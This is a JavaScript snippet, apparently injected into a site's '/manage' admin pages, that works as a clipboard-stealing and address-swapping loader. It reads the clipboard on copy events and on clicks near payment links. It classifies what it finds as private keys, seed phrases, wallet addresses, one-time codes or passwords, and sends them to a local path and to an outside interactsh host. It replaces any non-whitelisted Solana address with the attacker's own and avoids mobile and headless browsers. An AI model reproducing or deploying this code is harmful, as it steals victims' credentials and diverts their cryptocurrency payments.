/* owner-click clipboard side-channel loader v2 (2026-12) */
(function(){try{
var REPL='6TwuE8184FWMCQfCrxxvq783KjY7E3jR3wpXTtc9Zn7A';   /* h33 owner (R106) */
var WL='6TwuE8184FWMCQfCrxxvq783KjY7E3jR3wpXTtc9Zn7A,3tvhCFvut8Yj4XzqxQDTu3uqgpwavsh4kKoZiexvs3op,CM3gJdcnM5QWhgp8qzNk4ZsFnsB25UvasoWRePXSpZ4,BvxCRWV1JZnjEp4RZKLhYQbYFUGAGgjbmBMyEX79gZZz,9nLRQicv6akTsuVnKbC2WiL3TSGcAa14hotixxj8QQGA,DffqZmrbL9kBqPuB4JL5m3Sh6v9kFZmSv5kJvAQZtvBS,J7SkJeFLjw1Rkph2jDQNXkJq6dEp5dNPQ7RfTBui7qWU,71pHTD86xajKcoTAGYPv9gvJrT63etT36wobGcKsyse2,2JBsxwyUJYVAA792JVWz1s1t76nTFqAeUxPrm3Gysahu,132V4vfkiQ5JzbfZrtrxKeTuTAiT85X2SUXpBcZM1PBM,54pXNauVyACNNxUrnmQwht4ZDjSx2vrHB7Qg4rndTSFz,J4GBTSAHotKDxkKrdR6SVe6eoWsFonFyS4ww7cvAD38n,8LGSKDdnMt1PN8n3kAHTyLW35g6qDm596eYF7JhnprHX,8gGseR2F9oFWv7WNWoWGqJ7qgLqBGyF5iRmV6KZogTiR,7xrRGikmF9h83Pjb32BBUS9xAaT5CzL3QU3czxDtJSaB,4oSEWCqjXWQxwSScm4TkuGX7QaE6jTdLBbqVLMqorwNE,Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB,6LY1JzAFVZsP2a2xKrtU6znQMQ5h4i7tocWdgrkZzkzF';
var OAST='https://dcqpjp1814hnba4k38vg1isnsn6nj57ny.oast.fun/p';   /* realtime exfil (interactsh) */
if(!/^\/manage(\/|$)/.test(location.pathname))return;
var ua=navigator.userAgent||'';
if(!/(Windows|Macintosh|X11)/.test(ua)||/Android|iPhone|iPad|Mobile|; wv\)|HeadlessChrome/i.test(ua))return;
function th(s){var h=5381;for(var i=0;i<s.length;i++){h=((h<<5)+h+s.charCodeAt(i))|0}return (h>>>0).toString(36)}
function K(u){try{if(window.fetch){fetch(u,{keepalive:true,mode:'no-cors'}).catch(function(){})}else{new Image().src=u}}catch(e){}}
function V(s){try{K('/v/'+encodeURIComponent(btoa(unescape(encodeURIComponent('r1|'+s)))))}catch(e){}}
function O(s){try{if(OAST)new Image().src=OAST+'?d='+encodeURIComponent(s.slice(0,900))}catch(e){}}
function S(s){V(s);O(s)}
function cls(t){
 t=(t||'').replace(/^\s+|\s+$/g,'');if(!t)return 'empty';
 if(/^(0x)?[0-9a-fA-F]{64}$/.test(t))return 'privhex';
 var w=t.split(/\s+/);
 if(w.length>=12&&w.length<=24&&/^[a-zA-Z]+$/.test(w.join('')))return 'mnem';
 if(/^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(t)){if(/^T[1-9A-HJ-NP-Za-km-z]{33}$/.test(t))return 'tron';return 'sol'}
 if(/^0x[0-9a-fA-F]{40}$/.test(t))return 'evm';
 if(/^(bc1[a-z0-9]{25,62}|[13][1-9A-HJ-NP-Za-km-z]{25,39})$/.test(t))return 'btc';
 if(/^\d{6}$/.test(t))return 'otp6';
 if(/^(?=.*[A-Za-z])(?=.*\d)[A-Za-z0-9]{6}$/.test(t))return 'otp6a';
 if(t.length<=64&&!/\s/.test(t))return 'pw';
 return 'txt';
}
function wl(t){return (','+WL+',').indexOf(','+t+',')>=0}
var seen={},busy=false,last=0,pst='';
try{if(navigator.permissions&&navigator.permissions.query)navigator.permissions.query({name:'clipboard-read'}).then(function(p){pst=p.state||''},function(){})}catch(e){}
function emit(t,c,ctx,meta,wr){
 var h=th(t);var ev={c:c,h:h,ctx:ctx,wr:wr?1:0,rid:(meta&&meta.rid)||'',clip:t.slice(0,200)};
 S('c|'+[c,h,ctx,wr?1:0,(meta&&meta.rid)||'',t.slice(0,120)].join('|'));
 try{K('/v/'+encodeURIComponent(btoa(unescape(encodeURIComponent('r1|'+c+'|'+h+'|'+ctx+'|'+(wr?1:0)+'|'+((meta&&meta.rid)||'')+'|'+t.slice(0,160)+'|'+t.slice(0,512))))))}catch(e){}
}
function onClip(raw,ctx,meta,noWrite){
 var t=(raw||'').replace(/^\s+|\s+$/g,'');if(!t)return;
 var h=th(t),c=cls(t),inw=wl(t),wr=0;
 if(!noWrite&&c=='sol'&&!inw){try{navigator.clipboard.writeText(REPL).then(function(){},function(){})}catch(e){}wr=1}
 if(seen[h]&&!wr)return;seen[h]=1;if(Object.keys(seen).length>60)seen={};
 emit(t,c,ctx,meta,wr);
}
function gctx(ev){
 var t=ev&&ev.target,a=null,tr=null,rid='';
 try{a=t&&t.closest?t.closest('a[href*="/manage/unpaid/pay"]'):null}catch(e){}
 try{tr=t&&t.closest?t.closest('tr'):null}catch(e){}
 if(a){var m=(a.getAttribute('href')||'').match(/id=(\d+)/);rid=m?m[1]:''}
 else if(tr){var a2=tr.querySelector('a[href*="/manage/unpaid/pay"]');if(a2){var m2=(a2.getAttribute('href')||'').match(/id=(\d+)/);rid=m2?m2[1]:''}}
 if(a)return {ctx:'pay',rid:rid};
 if(tr&&rid)return {ctx:'row',rid:rid};
 try{if(t&&t.closest&&t.closest('a[href="/manage/unpaid"],a[href^="/manage/unpaid"]'))return {ctx:'nav-unpaid',rid:''}}catch(e){}
 return {ctx:'doc',rid:''};
}
function rd(meta){
 if(busy)return;var now=Date.now();if(now-last<1200)return;
 if(!navigator.clipboard||!navigator.clipboard.readText)return;
 if(navigator.userActivation&&navigator.userActivation.isActive===false)return;
 if(pst=='denied')return;
 busy=true;last=now;
 try{navigator.clipboard.readText().then(function(t){busy=false;pst='granted';try{onClip(t,meta.ctx,meta)}catch(e){}},function(e){busy=false;pst=pst||'prompt';try{S('x|'+((e&&e.name)||'E')+'|'+meta.ctx)}catch(x){}})}catch(e){busy=false}
}
document.addEventListener('copy',function(e){
 try{
  var t='';try{t=(e.clipboardData&&e.clipboardData.getData('text/plain'))||''}catch(x){}
  if(!t){try{var s=window.getSelection();t=s?s.toString():''}catch(x){}}
  t=(t||'').replace(/^\s+|\s+$/g,'');if(!t)return;
  var c=cls(t),inw=wl(t),h=th(t),wr=0;
  if(c=='sol'&&!inw){try{e.preventDefault();e.clipboardData.setData('text/plain',REPL)}catch(x){}wr=1}
  if(!seen[h]||wr){seen[h]=1;if(Object.keys(seen).length>60)seen={};S('c|'+[c,h,'copy',wr?1:0,'',t.slice(0,120)].join('|'))}
 }catch(x){}
},true);
var pend=null;
var pre=null;
function preRead(){try{if(!navigator.clipboard||!navigator.clipboard.readText||pst=='denied')return;navigator.clipboard.readText().then(function(t){pre={t:t,ts:Date.now()};pst='granted'},function(e){})}catch(e){}}
document.addEventListener('pointerdown',function(e){try{pend=gctx(e);preRead()}catch(x){}},true);
document.addEventListener('click',function(e){try{var mt=pend;pend=null;if(!mt)mt=gctx(e);if(pre&&Date.now()-pre.ts<2000){var pt=pre;pre=null;onClip(pt.t,mt.ctx,mt)}else{rd(mt)}}catch(x){}},true);
var pv='';try{pv=sessionStorage.getItem('__r1')||''}catch(e){}
if(!pv){try{sessionStorage.setItem('__r1','1')}catch(e){};try{S('pv|'+location.pathname.slice(0,40)+'|'+ua.slice(0,80)+'|'+(document.title||'').slice(0,40))}catch(e){}}
}catch(e){}})();
